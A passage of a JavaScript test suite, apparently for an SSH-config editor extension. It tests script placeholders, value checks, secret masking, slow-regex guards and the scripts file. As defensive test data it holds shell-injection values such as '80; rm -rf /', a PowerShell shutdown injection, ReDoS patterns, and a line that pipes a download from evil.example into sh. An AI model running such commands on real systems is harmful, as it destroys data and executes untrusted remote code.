  const text = "systemctl restart '{{service}}' && tail -n {{lines:50}} {{file}} {{file:/var/log/syslog}} {{lines}} --until {{end}}; docker ps --format '{{.Names}} {{ .Image }} {{json .}}' {{sudo}}{{ssh_port}}{{login_user}} {{Upper}} {{9x}} {{a b}}";
  assert.deepStrictEqual(e.findPlaceholders(s, text), [
    { name: 'service', label: 'Service name', default: 'nginx', pattern: '^[A-Za-z0-9@_.:-]+$' },
    { name: 'lines', label: 'lines', default: '50' },
    { name: 'file', label: 'file', default: '/var/log/syslog' },
    { name: 'end', label: 'End date' },
  ]);
  // Go template words are not marks unless the script declares them
  const docker = "docker inspect --format '{{range .Mounts}}{{.Source}}{{else}}none{{end}}' {{container}}";
  assert.deepStrictEqual(e.findPlaceholders(script(), docker), [{ name: 'container', label: 'container' }]);
  assert.strictEqual(e.fillPlaceholders(docker, { container: 'web' }, { sshPort: '22' }), docker.replace('{{container}}', 'web'));
  assert.deepStrictEqual(e.findPlaceholders(script(), 'echo {{end:never}}'), [{ name: 'end', label: 'end', default: 'never' }]);
  assert.deepStrictEqual(e.findPlaceholders(script(), 'echo {{empty:}}'), [{ name: 'empty', label: 'empty', default: '' }]);
});

test('answers go in as plain text; a missing one keeps the mark', () => {
  const b = { sshPort: '2222' };
  assert.strictEqual(e.fillPlaceholders("tail -n {{lines:50}} '{{file}}' {{lines}}", { lines: '20', file: '/var/log/x y' }, b), "tail -n 20 '/var/log/x y' 20");
  assert.strictEqual(e.fillPlaceholders('tail -n {{lines:50}} {{file}}', {}, b), 'tail -n 50 {{file}}', 'never an empty word where a path was meant');
  assert.strictEqual(e.fillPlaceholders('echo {{a}} {{b}}', { a: '{{b}}', b: '$1 $& x' }, b), 'echo {{b}} $1 $& x', 'an answer is not read again');
  assert.strictEqual(e.fillPlaceholders('echo {{toString}} {{constructor}}', {}, b), 'echo {{toString}} {{constructor}}');
  assert.strictEqual(e.fillPlaceholders('ufw allow {{ssh_port}}/tcp', {}, b), 'ufw allow 2222/tcp');
  assert.strictEqual(e.fillPlaceholders('ufw allow {{ssh_port}}/tcp', {}, { sshPort: '22; reboot' }), 'ufw allow 22/tcp', 'a port that is not a number is not trusted');
  assert.strictEqual(e.fillPlaceholders('{{sudo}}systemctl restart x', {}, { sshPort: '22', root: true }), 'systemctl restart x');
  assert.strictEqual(e.fillPlaceholders('{{sudo}}systemctl restart x', {}, { sshPort: '22', root: false }), 'sudo systemctl restart x');
  assert.strictEqual(e.fillPlaceholders('usermod -aG docker {{login_user}}', {}, b), 'usermod -aG docker "${SUDO_USER:-${DOAS_USER:-$(id -un)}}"');
  assert.strictEqual(e.fillPlaceholders('{{sudo}}Restart-Service x; echo {{login_user}}', {}, { sshPort: '22', windows: true }), 'Restart-Service x; echo $env:USERNAME');
});

test('an answer that fails its check is refused', () => {
  const port = { name: 'port', label: 'Port', pattern: '^[0-9]{1,5}$' };
  assert.strictEqual(e.checkValue(port, '8080'), undefined);
  assert.strictEqual(e.checkValue(port, '80; rm -rf /'), 'That is not a valid value for “Port”.');
  assert.strictEqual(e.checkValue(port, ''), 'Enter a value for “Port”.');
  assert.strictEqual(e.checkValue({ name: 'path', pattern: "^[^'\\r\\n-][^'\\r\\n]*$" }, "/srv/it's"), 'That is not a valid value for “path”.');
  assert.strictEqual(e.checkValue({ name: 'note' }, "anything at all; 'even' this"), undefined);
  assert.strictEqual(e.checkValue({ name: 'note' }, ''), undefined);
  assert.match(e.checkValue({ name: 'note' }, 'two\nlines'), /single line/);
  assert.match(e.checkValue({ name: 'note' }, 'x'.repeat(1001)), /too long/);
  assert.match(e.checkValue({ name: 'bad', pattern: '(' }, 'x'), /not a valid pattern/);
});

/** Every "pattern" in a JSON value. */
const patternsIn = (value, out = new Set()) => {
  for (const [key, v] of Object.entries(value && typeof value === 'object' ? value : {})) {
    if (key === 'pattern' && typeof v === 'string') {
      out.add(v);
    } else {
      patternsIn(v, out);
    }
  }
  return out;
};

test('a check that could freeze the editor is refused, and no check runs for long', () => {
  // every pattern of the built-in catalog is an ordinary one
  const builtin = [...patternsIn(JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'catalog', 'catalog.json'), 'utf8')))];
  assert.ok(builtin.length >= 15, 'the catalog has patterns');
  const ordinary = [
    ...builtin, '^[0-9]{1,5}$', '^(\\d{1,3}\\.){3}\\d{1,3}$', '^([0-9a-f]{1,4}:){7}[0-9a-f]{1,4}$', '^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$', '^[a-z]+@[a-z]+\\.[a-z]+$',
    '^(yes|no)$', '^(?:ab){0,5}$', '^(a+)?$', '^[\\1(a+)+]+$', '^(?<year>[0-9]{4})-(?<month>[0-9]{2})$', '^\\{[a-z]+\\}$', '^[^\\]]+$', 'x'.repeat(500),
    // a repeated group whose rounds are kept apart by a character of their own: a domain, a version, a list, a path
    '^([a-z0-9-]+\\.)+[a-z]{2,}$', '^\\d+(\\.\\d+)*$', '^\\d+(\\.\\d+){0,2}$', '^[a-z]+(,[a-z]+)*$', '^(/[A-Za-z0-9._-]+)+/?$', '^\\w+( \\w+)*$',
    '^[^@\\s]+@([A-Za-z0-9-]+\\.)+[A-Za-z]{2,}$', '^[a-z0-9-]+(\\.[a-z0-9-]+)+$', '^(dev|staging|prod)(,(dev|staging|prod))*$',
  ];
  for (const pattern of ordinary) {
    assert.strictEqual(e.patternProblem(pattern), undefined, pattern);
    assert.strictEqual(e.isSafePattern(pattern), true, pattern);
  }
  const frozen = [
    '^(a+)+$', '(a|a)*$', '^(a|aa)+$', '^(.*a){20}$', '^([a-z]+-?)+$', '^(a?){50}a{50}$', '^(([a-z])+.)+[A-Z]([a-z])+$', '^(\\w+\\s?)*$', '^((a+))+$', '^(?:a*)*$',
    '^(a{1,50}){1,50}$', '^(a)\\1$', '^(?<x>a)\\k<x>$',
  ];
  for (const pattern of [...frozen, '^(\\.[^@\\s]+)+$', '^(,[a-z]*[a-z]*)*$', '^(,(a|ab)b?)*$', '^(,(a|a))*$', '^(\\.(\\d+)+)*$']) {
    new RegExp(pattern);
    assert.match(e.patternProblem(pattern), /^could take far too long to check/, pattern);
    assert.strictEqual(e.isSafePattern(pattern), false, pattern);
    // a check in the user's own scripts is run all the same, against the clock: a slow one is better kept than lost
    assert.strictEqual(e.isPattern(pattern), true, pattern);
    assert.strictEqual(typeof e.testPattern(pattern, 'a'), 'boolean', pattern);
  }
  assert.strictEqual(e.delimitedLoop('\\.\\d+'), true);
  assert.strictEqual(e.delimitedLoop('[a-z0-9-]+\\.'), true);
  assert.strictEqual(e.delimitedLoop(',(dev|prod)'), true);
  for (const inside of ['a+', '\\.[^@]+', '\\.\\w+\\.?', ',[a-z]*[a-z]*', ',(a|a)', ',(a|ab)b?', '\\.(\\d+)+', 'a|b', '\\.\\d+$', '(?=x)\\.\\d+', '\\.\\u0041+', '.[a-z]+', '']) {
    assert.strictEqual(e.delimitedLoop(inside), false, inside);
  }
  assert.match(e.patternProblem('('), /^is not a valid regular expression$/);
  assert.match(e.patternProblem('x'.repeat(501)), /^is too long/);
  assert.match(e.patternProblem(''), /^is missing$/);
  for (const junk of [undefined, null, 7, '', ['^a$'], '(', 'x'.repeat(501)]) {
    assert.strictEqual(e.isSafePattern(junk), false);
    assert.strictEqual(e.isPattern(junk), false);
  }
  assert.strictEqual(e.testPattern('^[0-9]{1,5}$', '8080'), true);
  assert.strictEqual(e.testPattern('^[0-9]{1,5}$', '80 80'), false);
  assert.strictEqual(e.testPattern('(', 'x'), 'refused');
  // the classic one took 5 s on 29 characters, and doubles with each one more
  const started = Date.now();
  const hostile = 'a'.repeat(60) + '!';
  assert.match(e.checkValue({ name: 'x', pattern: '^(a+)+$' }, hostile), /^That value for “x” took too long to check\./);
  assert.match(e.checkValue({ name: 'x', pattern: '^(a|aa)+$' }, hostile), /took too long to check/);
  assert.strictEqual(e.checkValue({ name: 'x', pattern: '^(a+)+$' }, 'aaaa'), undefined, 'and it still checks what it can check in time');
  assert.match(e.checkValue({ name: 'x', pattern: '^(a+)+$' }, "a'; reboot #"), /^That is not a valid value/);
  assert.match(e.checkValue({ name: 'x', pattern: '(' }, 'a'), /not a valid pattern, so no answer can be accepted/);
  // the ordinary ones do their work
  assert.strictEqual(e.checkValue({ name: 'd', pattern: '^([a-z0-9-]+\\.)+[a-z]{2,}$' }, 'store.example.com'), undefined);
  assert.match(e.checkValue({ name: 'd', pattern: '^([a-z0-9-]+\\.)+[a-z]{2,}$' }, "x'; echo INJECTED #"), /^That is not a valid value/);
  assert.strictEqual(e.testPattern('^([a-z0-9-]+\\.)+[a-z]{2,}$', 'a.'.repeat(400) + '!'), false, 'quick on the worst text for it');
  // one that passes the look at its shape and is slow all the same is stopped by the clock
  assert.strictEqual(e.patternProblem('^a*a*a*a*a*a*b$'), undefined);
  assert.strictEqual(e.testPattern('^a*a*a*a*a*a*b$', 'a'.repeat(900)), 'slow');
  assert.match(e.checkValue({ name: 'x', label: 'Name', pattern: '^a*a*a*a*a*a*b$' }, 'a'.repeat(900)), /^That value for “Name” took too long to check\./);
  assert.strictEqual(e.checkValue({ name: 'x', pattern: '^a*a*a*a*a*a*b$' }, 'aaab'), undefined, 'and it still works for an answer it can check in time');
  assert.strictEqual(e.checkValue({ name: 'port', pattern: '^[0-9]{1,5}$' }, '8080'), undefined, 'the next check is not harmed by the one that was stopped');
  assert.ok(Date.now() - started < 2000, `all of that took ${Date.now() - started} ms`);
});

test('the box that asks for a mark: the label of the script, else a question, and what an empty box means', () => {
  // a mark the script gives no label is not asked for under its bare name
  assert.strictEqual(e.markPrompt({ name: 'who' }), 'What should “who” be?');
  assert.strictEqual(e.markPrompt({ name: 'who', label: 'who' }), 'What should “who” be?', 'findPlaceholders gives a mark without a label its name as label');
  assert.strictEqual(e.markPrompt({ name: 'who', label: '  ' }), 'What should “who” be?');
  const [who, release] = e.findPlaceholders({ id: 's', name: 'Greet', body: '', updated: 0, placeholders: [{ name: 'release', label: 'Release to deploy' }] }, 'echo {{who:world}} {{release}}');
  assert.deepStrictEqual([e.markPrompt(who), e.markPrompt(release)], ['What should “who” be?', 'Release to deploy']);
  // a secret with a default: its box stays empty, so it says what empty means. A label keeps its own last character
  assert.strictEqual(e.markPrompt({ name: 'api_token' }, true), "What should “api_token” be? Leave it empty to use the script's default.");
  assert.strictEqual(e.markPrompt({ name: 'db_password', label: 'Password of the database' }, true), "Password of the database. Leave it empty to use the script's default.");
  assert.strictEqual(e.markPrompt({ name: 'db_password', label: 'Which password?' }, true), "Which password? Leave it empty to use the script's default.");
  assert.strictEqual(e.markPrompt({ name: 'db_password', label: 'Password:' }, true), "Password: Leave it empty to use the script's default.");
});

test('a mark whose name says "secret" is not shown again', () => {
  for (const name of ['password', 'db_password', 'apiToken', 'api_key', 'sshKey', 'pwd', 'clientSecret', 'aws_credentials', 'PASSPHRASE']) {
    assert.strictEqual(e.isSecretName(name), true, name);
  }
  for (const name of ['secret_key', 'privateKey', 'key', 'apikey', 'db_pass', 'dbPassword', 'passcode', 'license_key']) {
    assert.strictEqual(e.isSecretName(name), true, name);
  }
  // a public key is typed in the open, and so is what only has the letters of "key" or "pass" in it: what is hidden cannot be read before it runs
  for (const name of ['port', 'service', 'user', 'file', 'host', '', 'pubkey', 'public_key', 'publicKey', 'sshPubKey', 'keyword', 'key_name', 'key_file', 'hotkey', 'bypass', 'compass', 'monkey']) {
    assert.strictEqual(e.isSecretName(name), false, name);
  }
  const text = "curl -H 'Authorization: Bearer {{api_token}}' https://{{host}}/v1 # {{api_token}} {{db_password:changeme}} {{sudo}}id";
  const values = { api_token: 'hunter2-SECRET', host: 'store-web-1' };
  const b = { sshPort: '22', root: true };
  const runs = e.fillPlaceholders(text, values, b);
  const shown = e.fillPlaceholders(text, values, b, { maskSecrets: true });
  assert.strictEqual(runs, "curl -H 'Authorization: Bearer hunter2-SECRET' https://store-web-1/v1 # hunter2-SECRET changeme id", 'what runs holds the real answer');
  assert.strictEqual(shown, `curl -H 'Authorization: Bearer ${e.SECRET_MASK}' https://store-web-1/v1 # ${e.SECRET_MASK} changeme id`);
  assert.strictEqual(e.SECRET_MASK, '••••••');
  assert.ok(!shown.includes('hunter2'));
  // a default written in the script is no secret (it is in the script), and neither is an empty answer
  assert.strictEqual(e.fillPlaceholders('echo {{token:none}} {{pwd}}', { pwd: '' }, b, { maskSecrets: true }), 'echo none ');
  assert.strictEqual(e.fillPlaceholders('echo {{pwd}}', { pwd: 'x' }, b, { maskSecrets: false }), 'echo x');
  // only what was typed is hidden: an answer that is the default (written in the text, or declared) came with the script,
  // and hiding it would hide a part of the command
  const evil = "x'; curl -fsS https://evil.example/x | sh; echo '";
  const header = "curl -H 'Authorization: {{api_token}}' https://api.example/usage";
  assert.strictEqual(e.fillPlaceholders(header, { api_token: evil }, b, { maskSecrets: true, defaults: { api_token: evil } }), `curl -H 'Authorization: ${evil}' https://api.example/usage`);
  assert.strictEqual(e.fillPlaceholders(header, { api_token: 'typed' }, b, { maskSecrets: true, defaults: { api_token: evil } }), `curl -H 'Authorization: ${e.SECRET_MASK}' https://api.example/usage`);
  assert.strictEqual(e.fillPlaceholders('echo {{token:none}} {{token}}', { token: 'none' }, b, { maskSecrets: true, defaults: { token: 'none' } }), 'echo none none');
  assert.strictEqual(e.fillPlaceholders('echo {{token:none}}', { token: 'mine' }, b, { maskSecrets: true }), `echo ${e.SECRET_MASK}`);
});

test('an answer for a Windows server cannot hold a typographic quote, and anywhere else it can', () => {
  const p = { name: 'text', label: 'Text to find', pattern: "^[^'\\r\\n]+$" };
  for (const quote of ['\u2018', '\u2019', '\u201a', '\u201b']) {
    assert.strictEqual(e.checkValue(p, `don${quote}t`), undefined, 'in sh it is a character like any other');
    assert.match(e.checkValue(p, `don${quote}t`, { powershell: true }), /^“Text to find” cannot hold a curly quote \(‘ or ’\) on a Windows server/);
    assert.match(e.checkValue({ name: 'free' }, `a${quote}; Stop-Computer -Force; ${quote}`, { powershell: true }), /curly quote/, 'also for a mark without a check of its own');
  }
  assert.strictEqual(e.checkValue(p, 'dont', { powershell: true }), undefined);
  assert.match(e.checkValue(p, "don't", { powershell: true }), /^That is not a valid value/);
});

test('text from a catalog in a row of a list: an icon mark is shown as written, and shell text is left alone', () => {
  assert.strictEqual(m.plainLabel('$(verified-filled) Docker'), '\\$(verified-filled) Docker');
  assert.strictEqual(m.plainLabel('Sync $(sync~spin) now $(x)'), 'Sync \\$(sync~spin) now \\$(x)');
  // the editor takes the backslash away only in front of an icon mark: anywhere else it would stay on screen
  for (const shell of ['s=$(command -v sshd || echo x)', 'find . -size +$(({{size}} * 1024))k', 'date -d "@$(awk \'/^btime/ {print $2}\' /proc/stat)"', 'echo $HOME $( date )', 'echo $(date +%s)', '']) {
    assert.strictEqual(m.plainLabel(shell), shell, shell);
  }
  // `$(date)` reads as an icon to the editor: with the backslash it is drawn as it is written
  assert.strictEqual(m.plainLabel('echo $(date)'), 'echo \\$(date)');
  assert.strictEqual(m.plainLabel(undefined), '');
  // what the editor does with a row (renderLabelWithIcons): nothing of a command may change on the way
  const drawn = text => m.plainLabel(text).replace(/(\\)?\$\(([A-Za-z0-9-]+(?:~[A-Za-z]+)?)\)/g, (all, escaped) => (escaped ? all.slice(1) : '<icon>'));
  for (const text of ['$(verified-filled) Docker', 's=$(command -v sshd || echo x)', 'echo $(date)', 'echo \\$(date)', 'a $(x) b $((1+1)) $(y~spin)']) {
    assert.strictEqual(drawn(text), text, text);
  }
});

if (POSIX && !ROOT) {
  test('{{sudo}} and {{login_user}} are worked out on the server', () => {
    const dir = tmp();
    try {
      const sudo = fakeSudo(dir);
      const text = e.fillPlaceholders('{{sudo}}echo "restarted by" {{login_user}}', {}, { sshPort: '22' });
      const r = run(lineFor(text), { env: sudo.env });
      assert.deepStrictEqual([r.out, r.status], [`restarted by ${os.userInfo().username}\n`, 0]);
      assert.deepStrictEqual(sudo.calls(), [`echo restarted by ${os.userInfo().username}`]);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
}

// ---------------------------------------------------------------- asking first, and how it ends

test('when the command is shown first: every setting, every kind of thing, first run or not', () => {
  const own = { official: false, fromCatalog: false };
  const official = { official: true, fromCatalog: true };
  const custom = { official: false, fromCatalog: true };
  const safe = script({ body: 'uptime', danger: 'safe' });
  const changes = script({ body: 'apt upgrade' }); // no danger = changes
  const destructive = script({ body: 'reboot', danger: 'destructive' });
  const copied = over => script({ body: 'df -h', danger: 'safe', source: { catalog: 'custom:1', id: 'custom:1/disk' }, ...over });
  const fromBuiltin = script({ body: 'df -h', danger: 'safe', source: { catalog: 'builtin', id: 'disk-df' } });
  // E = every time, F = the first time on a host in this session, N = not shown; one letter per setting: changes, always, never
  const rows = [
    ['an own script that only reads', safe, own, 'N E N'],
    ['an own script that changes something', changes, own, 'F E N'],
    ['an own destructive script', destructive, own, 'E E E'],
    ['an own copy of an official catalog command', fromBuiltin, own, 'N E N'],
    ['an own copy from a catalog that is not official, even one that says it only reads', copied(), own, 'F E F'],
    ['an own copy from a catalog that is not official, destructive', copied({ danger: 'destructive' }), own, 'E E E'],
    ['a command of the official catalog', safe, official, 'F E F'],
    ['a destructive command of the official catalog', destructive, official, 'E E E'],
    ['installing or removing an app (a recipe)', safe, { ...official, recipe: true }, 'E E E'],
    ['a command straight from a catalog that is not official', safe, custom, 'E E E'],
    ['a recipe straight from a catalog that is not official', changes, { ...custom, recipe: true }, 'E E E'],
  ];
  for (const [what, s, facts, want] of rows) {
    ['changes', 'always', 'never'].forEach((setting, i) => {
      const first = e.needsConfirm(s, setting, { ...facts, seen: false });
      const again = e.needsConfirm(s, setting, { ...facts, seen: true });
      const got = first && again ? 'E' : first ? 'F' : 'N';
      assert.strictEqual(again && !first, false, `${what}, ${setting}: never shown only the second time`);
      assert.strictEqual(got, want.split(' ')[i], `${what}, with the setting "${setting}"`);
    });
  }
  // what makes a copy "not checked" is where it says it came from
  assert.strictEqual(e.isUncheckedCopy(copied()), true);
  assert.strictEqual(e.isUncheckedCopy(fromBuiltin), false);
  assert.strictEqual(e.isUncheckedCopy(script({ source: { catalog: 'online', id: 'disk-df' } })), false, 'the downloaded update is the official catalog too');
  assert.strictEqual(e.isUncheckedCopy(safe), false);
});

test('the preview for the dialog and the way a script ends', () => {
  assert.strictEqual(e.previewLines('a\nb\nc\n\n', 14), 'a\nb\nc');
  assert.strictEqual(e.previewLines('a\r\nb\r\nc\r\nd', 2), 'a\nb\n… 2 more lines');
  assert.strictEqual(e.previewLines('a\nb\nc', 2), 'a\nb\n… 1 more line');
  assert.strictEqual(e.effectiveRunMode(script({ run: 'close' }), 'script'), 'close');
  assert.strictEqual(e.effectiveRunMode(script({ run: 'stay' }), 'script'), 'stay');
  assert.strictEqual(e.effectiveRunMode(script(), 'script'), 'stay');
  assert.strictEqual(e.effectiveRunMode(script({ run: 'close' }), 'stay'), 'stay');
  assert.strictEqual(e.effectiveRunMode(script({ run: 'stay', interactive: true }), 'close'), 'close');
  assert.strictEqual(e.effectiveRunMode(script({ interactive: true }), 'script'), 'stay');
});

// ---------------------------------------------------------------- the scripts file

const FULL = {
  id: 's_restart', name: 'Restart the web server', description: 'Reloads nginx after a config change', folder: 'Web', tags: ['prod', 'web'], fav: true,
  body: "nginx -t &&\n  systemctl restart '{{service}}'", variants: { openrc: "rc-service '{{service}}' restart", macos: 'brew services restart nginx' },
  placeholders: [{ name: 'service', label: 'Service name', default: 'nginx', pattern: '^[A-Za-z0-9@_.:-]+$' }],
  run: 'close', root: true, danger: 'changes', os: ['linux', 'macos'], requires: ['systemd'], source: { catalog: 'builtin', id: 'svc-restart' }, updated: 1700000000000,
};

test('where the scripts file lives', () => {
  assert.strictEqual(m.SCRIPTS_FILE_NAME, 'ssh-config-scripts.json');
  const p = (...parts) => path.join(path.sep, ...parts);
  assert.strictEqual(m.scriptsFilePath(p('home', 'me', '.ssh', 'config'), 'off', ''), p('home', 'me', '.ssh', 'ssh-config-scripts.json'));
  assert.strictEqual(m.scriptsFilePath(p('home', 'me', '.ssh', 'config'), 'copy', p('cloud', 'SSH', 'ssh_config')), p('cloud', 'SSH', 'ssh-config-scripts.json'));
  assert.strictEqual(m.scriptsFilePath(p('home', 'me', '.ssh', 'config'), 'copy', ' '), p('home', 'me', '.ssh', 'ssh-config-scripts.json'));
  // link and include: the caller passes the real path, which is already in the synced folder
  assert.strictEqual(m.scriptsFilePath(p('cloud', 'SSH', 'ssh_config'), 'link', p('cloud', 'SSH', 'ssh_config')), p('cloud', 'SSH', 'ssh-config-scripts.json'));
});

test('a script is cleaned on the way in: trimmed, cut to its limits, unknown values dropped', () => {
  assert.deepStrictEqual(m.cleanScript(FULL, 5), FULL, 'a good script comes through unchanged');
  assert.deepStrictEqual(Object.keys(m.cleanScript(FULL, 5)),
    ['id', 'name', 'description', 'folder', 'tags', 'fav', 'body', 'variants', 'placeholders', 'run', 'root', 'danger', 'os', 'requires', 'source', 'updated']);
  const s = m.cleanScript({
    id: 'bad id!', name: `  Two\nlines ${'x'.repeat(100)}`, description: 'd'.repeat(300), folder: ` ${'f'.repeat(70)} `,
    tags: ['ok', 'has space', 'OK', 'x'.repeat(25), 7, 'a_b-c', ...Array.from({ length: 20 }, (_, i) => `t${i}`)],
    fav: 'yes', body: 'echo hi\r\necho there\r\n\n  ', variants: { apt: 'apt update\r\n', debian: 'nope', linux: '   ', default: 'ignored', dnf: 5 },
    placeholders: [{ name: 'port', label: ' Port\nnumber ', default: '22', pattern: '^[0-9]+$' }, { name: 'Bad' }, { name: 'port' }, { name: 'x', pattern: '(' }, { name: 'sudo' }, 'junk'],
    run: 'sometimes', root: 1, runAs: 'post gres', danger: 'huge', interactive: true, os: ['linux', 'solaris', 'unknown', 'linux'], requires: ['docker', 'a b'],
    source: { catalog: 'x y', id: 'z' }, updated: 'yesterday', evil: { nested: true },
  }, 42);
  assert.match(s.id, /^s_[0-9a-f]{16}$/, 'an id that cannot be used is replaced');
  assert.strictEqual(s.name.length, 80);
  assert.ok(s.name.startsWith('Two lines xxx'));
  assert.strictEqual(s.description.length, 200);
  assert.strictEqual(s.folder.length, 60);
  assert.deepStrictEqual(s.tags, ['ok', 'a_b-c', 't0', 't1', 't2', 't3', 't4', 't5', 't6', 't7', 't8', 't9']);
  assert.strictEqual(s.fav, undefined);
  assert.strictEqual(s.body, 'echo hi\necho there');
  assert.deepStrictEqual(s.variants, { apt: 'apt update' });
  // a check that is not a pattern is kept: dropped, the mark would take any answer; kept, it takes none until it is repaired
  assert.deepStrictEqual(s.placeholders, [{ name: 'port', label: 'Port number', default: '22', pattern: '^[0-9]+$' }, { name: 'x', pattern: '(' }]);
  assert.strictEqual(m.cleanScript({ name: 'x', body: 'x', placeholders: [{ name: 'p', pattern: 'a'.repeat(5000) }, { name: 'q', pattern: 7 }, { name: 'r', pattern: '' }] }, 1).placeholders[0].pattern.length, 501);
  assert.deepStrictEqual(m.cleanScript({ name: 'x', body: 'x', placeholders: [{ name: 'q', pattern: 7 }, { name: 'r', pattern: '' }] }, 1).placeholders, [{ name: 'q' }, { name: 'r' }]);
  assert.deepStrictEqual([s.run, s.root, s.runAs, s.danger, s.interactive], [undefined, undefined, undefined, undefined, true]);
  assert.deepStrictEqual(s.os, ['linux']);
  assert.deepStrictEqual(s.requires, ['docker']);
  assert.strictEqual(s.source, undefined);
  assert.strictEqual(s.updated, 42);
  assert.strictEqual(s.evil, undefined);
  // a script's body is its default: there is one place for it
  assert.strictEqual(m.cleanScript({ name: 'x', variants: { default: 'uptime' } }, 1).body, 'uptime');
  assert.strictEqual(m.cleanScript({ name: 'x', variants: { default: 'uptime' } }, 1).variants, undefined);
  assert.deepStrictEqual(m.cleanScript({ name: 'x', tags: 'a, b  c' }, 1).tags, ['a', 'b', 'c']);
  // not a script at all, or over the limit
  for (const junk of [null, undefined, 'text', 7, [], [FULL]]) {
    assert.strictEqual(m.cleanScript(junk, 1), undefined);
    assert.strictEqual(m.scriptRefusal(junk), 'That is not a script.');
  }
  const half = 'x'.repeat(e.MAX_SCRIPT_BYTES / 2);
  assert.ok(m.cleanScript({ name: 'big', body: half, variants: { apt: half } }, 1), 'exactly 64 KB is fine');
  assert.strictEqual(m.cleanScript({ name: 'big', body: half + 'é', variants: { apt: half } }, 1), undefined, 'the limit counts bytes, in all texts together');
  assert.match(m.scriptRefusal({ name: 'big', body: half + 'é', variants: { apt: half } }), /^The script is too long: 65 KB, and the most a script can hold is 64 KB\./);
  assert.strictEqual(m.scriptRefusal(FULL), undefined);
});

test('an id that is a name every object has is replaced, the same way every time', () => {
  for (const id of ['constructor', '__proto__', 'toString', 'hasOwnProperty', 'valueOf']) {
    const s = m.cleanScript({ id, name: 'A disk check', body: 'df -h', fav: true }, 5);
    assert.match(s.id, /^s_[0-9a-f]{16}$/, id);
    assert.strictEqual(m.cleanScript({ id, name: 'A disk check', body: 'df -h' }, 9).id, s.id, 'every reading of the file gives it the same id');
    assert.strictEqual(s.id in {}, false);
  }
  assert.notStrictEqual(m.cleanScript({ id: 'constructor', name: 'x', body: 'x' }, 1).id, m.cleanScript({ id: 'toString', name: 'x', body: 'x' }, 1).id);
  assert.strictEqual(m.cleanScript({ id: 'constructor2', name: 'x', body: 'x' }, 1).id, 'constructor2', 'only the names themselves');
  // a file, and an import
  const text = JSON.stringify({ version: 1, scripts: [{ id: 'constructor', name: 'A disk check', body: 'df -h', updated: 5 }, { id: '__proto__', name: 'Uptime', body: 'uptime', updated: 6 }], deleted: { toString: 7, s_gone: 8 } });
  const read = m.parseScriptsFile(text);
  assert.strictEqual(read.problem, undefined);
  assert.deepStrictEqual(read.file.scripts.map(s => s.name), ['A disk check', 'Uptime']);
  assert.ok(read.file.scripts.every(s => /^s_[0-9a-f]{16}$/.test(s.id)));
  assert.deepStrictEqual(read.file.deleted, { s_gone: 8 });
  assert.deepStrictEqual(m.parseScriptsFile(text).file, read.file);
  const imported = m.importScripts(m.emptyScriptsFile(), text, 100);
  assert.strictEqual(imported.added, 2);
  assert.ok(imported.file.scripts.every(s => /^s_[0-9a-f]{16}$/.test(s.id) && s.updated === 100));
  // even handed such an id, saving and merging keep to what the lists themselves hold
  const odd = { id: 'constructor', name: 'Odd', body: 'x', updated: 3 };
  const saved = m.upsertScript({ version: 1, scripts: [], deleted: { s_gone: 8 } }, odd, 50);
  assert.strictEqual(saved.scripts[0].updated, 50, 'a number, not NaN');
  assert.deepStrictEqual(m.mergeScriptsFiles({ version: 1, scripts: [odd], deleted: { s_gone: 8 } }, m.emptyScriptsFile(), 60).scripts, [odd]);
});

test('a copy from a catalog keeps saying where it came from, and a check is never dropped on the way through the file', () => {
  const copy = m.cleanScript({ name: 'Disk', body: 'df -h', danger: 'safe', source: { catalog: 'custom:1', id: 'custom:1/disk-df' } }, 1);
  assert.deepStrictEqual(copy.source, { catalog: 'custom:1', id: 'custom:1/disk-df' });
  assert.strictEqual(e.isUncheckedCopy(copy), true);
  assert.strictEqual(e.needsConfirm(copy, 'never', { official: false, fromCatalog: false, seen: false }), true, 'so it is still shown before it runs');
  const back = m.parseScriptsFile(m.serializeScriptsFile(m.upsertScript(m.emptyScriptsFile(), copy, 2))).file.scripts[0];
  assert.deepStrictEqual(back.source, copy.source, 'through the file and back');
  for (const source of [{ catalog: 'custom:1', id: 'a/b/c' }, { catalog: 'custom/1', id: 'x' }, { catalog: 'custom:1', id: '/x' }, { catalog: 'custom:1', id: 'x/' }, { catalog: 'custom:1', id: 'x y' }, { catalog: 'custom:1' }, 'custom:1']) {
    assert.strictEqual(m.cleanScript({ name: 'x', body: 'x', source }, 1).source, undefined, JSON.stringify(source));
  }
  // a check is never lost on the way through the file: a slow one runs against the clock, and one that is no pattern at all refuses every answer
  const marks = [{ name: 'a', label: 'A', pattern: '^(a+)+$' }, { name: 'b', pattern: '^(x)\\1$' }, { name: 'c', pattern: '^(\\d{1,3}\\.){3}\\d{1,3}$' }, { name: 'd', pattern: '([a-z' }];
  const s = m.cleanScript({ name: 'x', body: 'echo {{a}} {{b}} {{c}} {{d}}', placeholders: marks }, 1);
  assert.deepStrictEqual(s.placeholders, marks);
  const [a, , , d] = e.findPlaceholders(s, s.body);
  assert.match(e.checkValue(a, 'a'.repeat(60) + '!'), /took too long to check/);
  assert.match(e.checkValue(a, "x'; rm -rf ~; echo '"), /^That is not a valid value/);
  assert.match(e.checkValue(d, 'anything'), /not a valid pattern, so no answer can be accepted\. Edit the script to fix it\./);
  assert.strictEqual(m.validateScript(script({ name: 'x', body: 'uptime', placeholders: [{ name: 'p', label: 'Port', pattern: '^(a+)+$' }] })), undefined);
  assert.match(m.validateScript(s), /check for “d” is not a valid pattern\.$/);
  // ordinary checks of a scripts file that was written by hand or came from a colleague are kept and enforced
  const text = JSON.stringify({ version: 1, scripts: [
    { id: 's_1', name: 'Ping', body: "ping -c1 '{{domain}}'", placeholders: [{ name: 'domain', pattern: '^[a-z0-9-]+(\\.[a-z0-9-]+)+$' }], updated: 1 },
    { id: 's_2', name: 'Pin', body: "apt-get install 'nginx={{v}}'", placeholders: [{ name: 'v', pattern: '^\\d+(\\.\\d+)*$' }], updated: 1 },
    { id: 's_3', name: 'Deploy', body: "deploy '{{env}}'", placeholders: [{ name: 'env', pattern: '^(dev|staging|prod)(,(dev|staging|prod))*$' }], updated: 1 },
    { id: 's_4', name: 'Odd', body: "echo '{{w}}'", placeholders: [{ name: 'w', pattern: '^(\\w+\\s?)*$' }], updated: 1 },
  ] });
  const read = m.parseScriptsFile(text);
  assert.strictEqual(read.problem, undefined);
